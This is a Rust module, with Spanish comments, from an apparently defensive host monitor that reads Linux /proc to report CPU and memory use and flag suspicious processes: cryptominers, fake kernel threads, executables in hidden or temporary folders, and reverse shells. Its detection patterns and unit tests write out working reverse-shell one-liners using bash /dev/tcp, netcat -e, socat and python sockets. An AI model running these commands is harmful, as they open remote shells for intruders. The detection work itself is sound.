//! Procesos: lectura de `/proc`, CPU medida entre dos lecturas y marcas de
//! procesos sospechosos.

use std::collections::HashMap;
use std::os::unix::fs::MetadataExt;
use std::path::Path;
use std::time::Instant;

use ceci_protocol::{ProcessInfo, ProcessReport, SecuritySeverity};

use super::util::{clip, read, users_by_uid};

/// Ticks por segundo de `/proc/<pid>/stat` (USER_HZ, 100 en Linux).
const HZ: f64 = 100.0;
/// `PF_KTHREAD` en los flags del proceso.
const PF_KTHREAD: u64 = 0x0020_0000;
const TOP: usize = 15;

/// Lo que se lee de un proceso en un momento.
#[derive(Debug, Clone)]
pub struct Proc {
    pub pid: u32,
    pub ppid: u32,
    pub uid: u32,
    pub name: String,
    pub cmdline: String,
    pub exe: Option<String>,
    pub kernel_thread: bool,
    /// utime + stime, en ticks.
    pub ticks: u64,
    /// Arranque, en ticks desde el boot.
    pub start_ticks: u64,
    pub rss_kb: u64,
}

/// Campos de `/proc/<pid>/stat` que importan.
#[derive(Debug, PartialEq)]
pub struct Stat {
    pub name: String,
    pub ppid: u32,
    pub flags: u64,
    pub ticks: u64,
    pub start_ticks: u64,
}

/// `/proc/<pid>/stat`: el nombre va entre paréntesis y puede tener espacios
/// o paréntesis, así que se corta en el último `)`.
pub fn parse_stat(text: &str) -> Option<Stat> {
    let open = text.find('(')?;
    let close = text.rfind(')')?;
    let name = text.get(open + 1..close)?.to_string();
    let rest: Vec<&str> = text.get(close + 1..)?.split_whitespace().collect();
    // rest[0] es el campo 3 (state).
    let field = |n: usize| rest.get(n - 3).and_then(|v| v.parse::<u64>().ok());
    Some(Stat {
        name,
        ppid: field(4)? as u32,
        flags: field(9).unwrap_or(0),
        ticks: field(14)? + field(15)?,
        start_ticks: field(22).unwrap_or(0),
    })
}

fn read_proc(pid: u32) -> Option<Proc> {
    let dir = Path::new("/proc").join(pid.to_string());
    let stat = parse_stat(&std::fs::read_to_string(dir.join("stat")).ok()?)?;
    let uid = std::fs::metadata(&dir).ok()?.uid();
    let cmdline = std::fs::read(dir.join("cmdline"))
        .map(|b| {
            let s = String::from_utf8_lossy(&b).replace('\0', " ");
            clip(s.trim(), 300)
        })
        .unwrap_or_default();
    let exe = std::fs::read_link(dir.join("exe")).ok().map(|p| p.to_string_lossy().into_owned());
    let rss_kb = read(dir.join("status"))
        .and_then(|s| {
            s.lines()
                .find(|l| l.starts_with("VmRSS:"))
                .and_then(|l| l.split_whitespace().nth(1).and_then(|v| v.parse().ok()))
        })
        .unwrap_or(0);
    Some(Proc {
        pid,
        ppid: stat.ppid,
        uid,
        name: stat.name,
        cmdline,
        exe,
        kernel_thread: stat.flags & PF_KTHREAD != 0 || pid == 2 || stat.ppid == 2,
        ticks: stat.ticks,
        start_ticks: stat.start_ticks,
        rss_kb,
    })
}

/// Todos los procesos en un momento.
pub struct Snapshot {
    pub at: Instant,
    pub uptime: f64,
    pub procs: HashMap<u32, Proc>,
}

impl Snapshot {
    pub fn take() -> Self {
        let uptime =
            read("/proc/uptime").and_then(|u| u.split_whitespace().next().and_then(|s| s.parse().ok())).unwrap_or(0.0);
        let procs = std::fs::read_dir("/proc")
            .map(|entries| {
                entries
                    .flatten()
                    .filter_map(|e| e.file_name().to_str().and_then(|n| n.parse::<u32>().ok()))
                    .filter_map(read_proc)
                    .map(|p| (p.pid, p))
                    .collect()
            })
            .unwrap_or_default();
        Self { at: Instant::now(), uptime, procs }
    }
}

/// CPU (en % de un núcleo) de cada proceso de `b`, entre `a` y `b`. Los que
/// nacieron en el medio se miden desde que arrancaron.
pub fn cpu_between(a: &Snapshot, b: &Snapshot) -> HashMap<u32, f32> {
    let window = b.at.duration_since(a.at).as_secs_f64().max(0.1);
    b.procs
        .values()
        .map(|p| {
            let before = a.procs.get(&p.pid).filter(|old| old.start_ticks == p.start_ticks);
            let (ticks, secs) = match before {
                Some(old) => (p.ticks.saturating_sub(old.ticks), window),
                None => (p.ticks, (b.uptime - p.start_ticks as f64 / HZ).clamp(0.1, window)),
            };
            (p.pid, (ticks as f64 / HZ / secs * 100.0) as f32)
        })
        .collect()
}

// ---------------------------------------------------------------- sospechosos

/// Nombres de mineros y de malware conocido que mina.
const MINERS: &[&str] = &[
    "xmrig",
    "xmr-stak",
    "xmr-stak-cpu",
    "minerd",
    "cpuminer",
    "cpuminer-multi",
    "cgminer",
    "bfgminer",
    "ethminer",
    "nbminer",
    "lolminer",
    "phoenixminer",
    "t-rex",
    "teamredminer",
    "srbminer",
    "kdevtmpfsi",
    "kinsing",
    "kthreaddi",
    "kthreaddk",
    "watchbog",
];

/// Hilos del kernel que el malware suele imitar.
const KTHREAD_NAMES: &[&str] = &[
    "kworker",
    "kthreadd",
    "ksoftirqd",
    "kswapd",
    "migration/",
    "rcu_sched",
    "rcu_preempt",
    "watchdog/",
    "kauditd",
    "khugepaged",
    "kcompactd",
    "kblockd",
    "kintegrityd",
];

/// Carpetas ocultas habituales en una máquina de desarrollo.
const HIDDEN_OK: &[&str] = &[
    ".local",
    ".cargo",
    ".rustup",
    ".nvm",
    ".npm",
    ".bun",
    ".deno",
    ".volta",
    ".pyenv",
    ".sdkman",
    ".vscode",
    ".vscode-server",
    ".vscode-oss",
    ".cursor",
    ".cursor-server",
    ".windsurf",
    ".cache",
    ".config",
    ".claude",
    ".codex",
    ".gradle",
    ".m2",
    ".opam",
    ".ghcup",
    ".cabal",
    ".dotnet",
    ".juliaup",
    ".mozilla",
    ".steam",
    ".var",
    ".nix-profile",
    ".asdf",
    ".mise",
    ".linuxbrew",
    ".jdks",
    ".android",
    ".ollama",
];

/// Programas que es normal ver con mucha CPU un rato.
const BUSY_OK: &[&str] = &[
    "firefox",
    "firefox-esr",
    "Web Content",
    "Isolated Web Co",
    "chrome",
    "chromium",
    "brave",
    "code",
    "electron",
    "rustc",
    "cargo",
    "cc1",
    "cc1plus",
    "ld",
    "ld.lld",
    "mold",
    "clang",
    "gcc",
    "ollama",
    "ollama_llama_se",
    "llama-server",
    "ffmpeg",
    "Xorg",
    "Xwayland",
    "sway",
    "gnome-shell",
    "kwin_wayland",
    "kwin_x11",
    "pipewire",
    "ceci-worker",
    "apt",
    "dpkg",
    "unattended-upgr",
    "find",
    "updatedb",
    "tracker-miner-f",
];

/// Una marca y lo grave que es.
#[derive(Debug, Clone, PartialEq)]
pub struct Flag {
    pub severity: SecuritySeverity,
    pub text: String,
}

fn flag(severity: SecuritySeverity, text: impl Into<String>) -> Flag {
    Flag { severity, text: text.into() }
}

fn basename(s: &str) -> &str {
    s.rsplit('/').next().unwrap_or(s)
}

/// Patrones de shell inversa en una línea de comando.
fn reverse_shell(cmd: &str) -> Option<&'static str> {
    let lower = cmd.to_lowercase();
    let words: Vec<&str> = lower.split_whitespace().collect();
    let argv0 = words.first().map(|w| basename(w)).unwrap_or("");
    if lower.contains("/dev/tcp/") || lower.contains("/dev/udp/") {
        return Some("redirige a /dev/tcp (shell inversa)");
    }
    let interactive = words.windows(2).any(|w| matches!(w[0], "sh" | "bash" | "/bin/sh" | "/bin/bash") && w[1] == "-i");
    if interactive && (lower.contains(">&") || lower.contains("0<&") || lower.contains("|nc") || lower.contains("| nc"))
    {
        return Some("shell interactiva redirigida (shell inversa)");
    }
    if matches!(argv0, "nc" | "ncat" | "netcat" | "nc.traditional" | "nc.openbsd")
        && words.iter().any(|w| *w == "-e" || *w == "-c")
    {
        return Some("netcat ejecutando un programa (-e/-c)");
    }
    if argv0 == "socat" && (lower.contains("exec:") || lower.contains("system:")) {
        return Some("socat conectando un programa a la red");
    }
    if argv0.starts_with("python")
        && words.contains(&"-c")
        && lower.contains("socket")
        && (lower.contains("subprocess") || lower.contains("pty") || lower.contains("dup2"))
    {
        return Some("python abriendo una shell por socket");
    }
    if argv0 == "perl" && lower.contains("socket") && lower.contains("exec") {
        return Some("perl abriendo una shell por socket");
    }
    if argv0.starts_with("php") && lower.contains("fsockopen") {
        return Some("php abriendo una shell por socket");
    }
    if lower.contains("mkfifo") && (lower.contains("nc ") || lower.contains("telnet ")) {
        return Some("fifo + netcat (shell inversa)");
    }
    None
}

/// Lo que se evalúa de un proceso.
pub struct Candidate<'a> {
    pub name: &'a str,
    pub cmdline: &'a str,
    pub exe: Option<&'a str>,
    pub kernel_thread: bool,
    pub cpu_percent: f32,
    /// La CPU se midió durante bastante tiempo (para "CPU sostenida").
    pub long_window: bool,
}

/// Marcas de un proceso; vacío si no llama la atención.
pub fn flags(c: &Candidate, exe_exists: impl Fn(&str) -> bool) -> Vec<Flag> {
    use SecuritySeverity::*;
    if c.kernel_thread {
        return Vec::new();
    }
    let mut out = Vec::new();
    let argv0 = c.cmdline.split_whitespace().next().unwrap_or("");
    let exe = c.exe.unwrap_or("");
    let (exe_path, deleted) = match exe.strip_suffix(" (deleted)") {
        Some(p) => (p, true),
        None => (exe, false),
    };

    // Ejecutable en lugares temporales (las AppImage se montan en /tmp/.mount_*).
    let appimage = exe_path.starts_with("/tmp/.mount_");
    for dir in ["/tmp/", "/var/tmp/", "/dev/shm/"] {
        if !appimage && (exe_path.starts_with(dir) || argv0.starts_with(dir)) {
            out.push(flag(High, format!("ejecutable en {}", dir.trim_end_matches('/'))));
            break;
        }
    }
    // Carpetas o archivos ocultos. Manda la primera carpeta oculta de la ruta:
    // si es una conocida (~/.cargo, ~/.local…) no se marca.
    let path = if exe_path.is_empty() { argv0 } else { exe_path };
    if path.starts_with('/') && !appimage {
        let parts: Vec<&str> = path.split('/').filter(|p| !p.is_empty()).collect();
        let dirs = &parts[..parts.len().saturating_sub(1)];
        let hidden_dir = dirs.iter().find(|p| p.starts_with('.') && **p != "." && **p != "..");
        if let Some(dir) = hidden_dir.filter(|d| !HIDDEN_OK.contains(d)) {
            out.push(flag(High, format!("ejecutable dentro de una carpeta oculta ({dir})")));
        } else if parts.last().is_some_and(|f| f.starts_with('.')) {
            out.push(flag(High, "el ejecutable es un archivo oculto"));
        }
    }
    // Ejecutable borrado del disco (si sólo se actualizó, el archivo sigue ahí).
    if deleted && !exe_path.is_empty() && !exe_exists(exe_path) {
        out.push(flag(High, "su ejecutable fue borrado del disco"));
    }
    // Mineros.
    let names = [c.name, basename(argv0), basename(exe_path)].map(str::to_lowercase);
    if names.iter().any(|n| MINERS.contains(&n.as_str())) {
        out.push(flag(Critical, "nombre de minero de criptomonedas conocido"));
    } else if c.cmdline.contains("stratum+tcp://") || c.cmdline.contains("stratum+ssl://") {
        out.push(flag(Critical, "se conecta a un pool de minería (stratum)"));
    }
    // Shells inversas.
    if let Some(why) = reverse_shell(c.cmdline) {
        out.push(flag(Critical, why));
    }
    // Se hace pasar por un hilo del kernel.
    let bracketed = c.cmdline.starts_with('[') && c.cmdline.contains(']');
    if bracketed || KTHREAD_NAMES.iter().any(|k| c.name.starts_with(k)) {
        out.push(flag(High, "se hace pasar por un hilo del kernel"));
    }
    // CPU alta sostenida en algo que no se espera.
    if c.long_window && c.cpu_percent > 80.0 {
        let known = names.iter().any(|n| BUSY_OK.iter().any(|b| n.starts_with(&b.to_lowercase())));
        if !known {
            out.push(flag(Medium, format!("CPU alta sostenida ({:.0}% de un núcleo)", c.cpu_percent)));
        }
    }
    out
}

/// Informe de procesos de `b`, con la CPU medida desde `a`. También devuelve
/// la gravedad de cada sospechoso (por pid).
pub fn report(a: &Snapshot, b: &Snapshot) -> (ProcessReport, HashMap<u32, SecuritySeverity>) {
    let cpu = cpu_between(a, b);
    let users = users_by_uid();
    let boot = boot_time();
    let me = std::process::id();
    let long_window = b.at.duration_since(a.at).as_secs() >= 60;

    let mut by_user: HashMap<String, u32> = HashMap::new();
    let mut infos = Vec::with_capacity(b.procs.len());
    let mut levels = HashMap::new();
    for p in b.procs.values() {
        let user = users.get(&p.uid).cloned().unwrap_or_else(|| p.uid.to_string());
        *by_user.entry(user.clone()).or_default() += 1;
        let cpu_percent = cpu.get(&p.pid).copied().unwrap_or(0.0);
        let found = if p.pid == me {
            Vec::new()
        } else {
            let candidate = Candidate {
                name: &p.name,
                cmdline: &p.cmdline,
                exe: p.exe.as_deref(),
                kernel_thread: p.kernel_thread,
                cpu_percent,
                long_window,
            };
            flags(&candidate, |path| Path::new(path).exists())
        };
        if let Some(worst) = found.iter().map(|f| f.severity).max() {
            levels.insert(p.pid, worst);
        }
        infos.push(ProcessInfo {
            pid: p.pid,
            ppid: p.ppid,
            user,
            name: p.name.clone(),
            command: if p.cmdline.is_empty() { format!("[{}]", p.name) } else { p.cmdline.clone() },
            exe: p.exe.clone(),
            cpu_percent: (cpu_percent * 10.0).round() / 10.0,
            mem_mb: p.rss_kb / 1024,
            started_at: boot + (p.start_ticks as f64 / HZ) as u64,
            flags: found.into_iter().map(|f| f.text).collect(),
        });
    }

    let mut by_user: Vec<(String, u32)> = by_user.into_iter().collect();
    by_user.sort_by(|a, b| b.1.cmp(&a.1).then_with(|| a.0.cmp(&b.0)));

    let mut top_cpu: Vec<ProcessInfo> = infos.iter().filter(|p| p.cpu_percent > 0.0).cloned().collect();
    top_cpu.sort_by(|a, b| b.cpu_percent.total_cmp(&a.cpu_percent));
    top_cpu.truncate(TOP);
    let mut top_memory = infos.clone();
    top_memory.sort_by_key(|p| std::cmp::Reverse(p.mem_mb));
    top_memory.truncate(TOP);
    let mut suspicious: Vec<ProcessInfo> = infos.iter().filter(|p| !p.flags.is_empty()).cloned().collect();
    suspicious.sort_by_key(|p| std::cmp::Reverse(levels.get(&p.pid).copied().unwrap_or_default()));
    suspicious.truncate(50);

    let report = ProcessReport { total: infos.len() as u32, by_user, top_cpu, top_memory, suspicious };
    (report, levels)
}

/// Segundos Unix del arranque (`btime` de `/proc/stat`).
pub fn boot_time() -> u64 {
    read("/proc/stat")
        .and_then(|s| s.lines().find_map(|l| l.strip_prefix("btime ").and_then(|v| v.trim().parse().ok())))
        .unwrap_or(0)
}

#[cfg(test)]
mod tests {
    use super::*;

    fn cand<'a>(name: &'a str, cmdline: &'a str, exe: Option<&'a str>) -> Candidate<'a> {
        Candidate { name, cmdline, exe, kernel_thread: false, cpu_percent: 0.0, long_window: false }
    }

    fn texts(c: &Candidate) -> Vec<String> {
        flags(c, |_| false).into_iter().map(|f| f.text).collect()
    }

    #[test]
    fn stat_con_parentesis_en_el_nombre() {
        let s = parse_stat("1234 (tmux: server (x)) S 1 1234 1234 0 -1 4194560 100 0 0 0 250 50 0 0 20 0 1 0 9876 24854528 3666 18446744073709551615").unwrap();
        assert_eq!(s.name, "tmux: server (x)");
        assert_eq!(s.ppid, 1);
        assert_eq!(s.ticks, 300);
        assert_eq!(s.start_ticks, 9876);
        let k = parse_stat("2 (kthreadd) S 0 0 0 0 -1 2129984 0 0 0 0 0 0 0 0 20 0 1 0 9 0 0").unwrap();
        assert_ne!(k.flags & PF_KTHREAD, 0);
        assert!(parse_stat("basura").is_none());
    }

    #[test]
    fn procesos_normales_sin_marcas() {
        assert!(
            texts(&cand("firefox", "/usr/lib/firefox/firefox -contentproc", Some("/usr/lib/firefox/firefox")))
                .is_empty()
        );
        assert!(
            texts(&cand("cargo", "/home/u/.cargo/bin/cargo build", Some("/home/u/.rustup/toolchains/x/bin/cargo")))
                .is_empty()
        );
        assert!(texts(&cand("bash", "bash -i", Some("/usr/bin/bash"))).is_empty());
        // Hilo del kernel de verdad.
        let k = Candidate { kernel_thread: true, ..cand("kworker/0:1", "", None) };
        assert!(flags(&k, |_| false).is_empty());
        // Actualizado por apt: el archivo sigue existiendo.
        let up = cand("sshd", "sshd: /usr/sbin/sshd", Some("/usr/sbin/sshd (deleted)"));
        assert!(flags(&up, |_| true).is_empty());
    }

    #[test]
    fn marcas_de_ubicacion() {
        let t = texts(&cand("x", "/tmp/.x/run", Some("/tmp/.x/run")));
        assert!(t.iter().any(|f| f.contains("/tmp")));
        assert!(t.iter().any(|f| f.contains("oculta")));
        let t = texts(&cand("svc", "/home/u/.hidden/svc", Some("/home/u/.hidden/svc")));
        assert_eq!(t, ["ejecutable dentro de una carpeta oculta (.hidden)"]);
        let t = texts(&cand("svc", "svc", Some("/dev/shm/svc (deleted)")));
        assert!(t.iter().any(|f| f.contains("borrado")));
    }

    #[test]
    fn mineros_y_shells_inversas() {
        let f = flags(&cand("xmrig", "./xmrig -o pool:3333", Some("/opt/x/xmrig")), |_| true);
        assert_eq!(f[0].severity, SecuritySeverity::Critical);
        assert!(!texts(&cand("bash", "bash -c bash -i >& /dev/tcp/10.0.0.1/4444 0>&1", None)).is_empty());
        assert!(!texts(&cand("nc", "nc -e /bin/sh 10.0.0.1 4444", None)).is_empty());
        assert!(!texts(&cand("socat", "socat TCP:10.0.0.1:4444 EXEC:/bin/bash", None)).is_empty());
        let py = "python3 -c import socket,subprocess,os;s=socket.socket();s.connect(('h',1));os.dup2(s.fileno(),0)";
        assert!(!texts(&cand("python3", py, None)).is_empty());
        assert!(texts(&cand("nc", "nc -l 8080", None)).is_empty());
    }

    #[test]
    fn disfrazado_de_hilo_del_kernel() {
        let t = texts(&cand("kworker", "[kworker/0:2]", Some("/usr/bin/python3")));
        assert!(t.iter().any(|f| f.contains("hilo del kernel")));
    }

    #[test]
    fn cpu_sostenida_salvo_conocidos() {
        let busy = Candidate { cpu_percent: 95.0, long_window: true, ..cand("weird", "/usr/bin/weird", None) };
        assert!(texts(&busy).iter().any(|f| f.contains("CPU")));
        let rustc = Candidate { cpu_percent: 95.0, long_window: true, ..cand("rustc", "rustc --crate-name x", None) };
        assert!(texts(&rustc).is_empty());
        let short = Candidate { cpu_percent: 95.0, long_window: false, ..cand("weird", "/usr/bin/weird", None) };
        assert!(texts(&short).is_empty());
    }
}
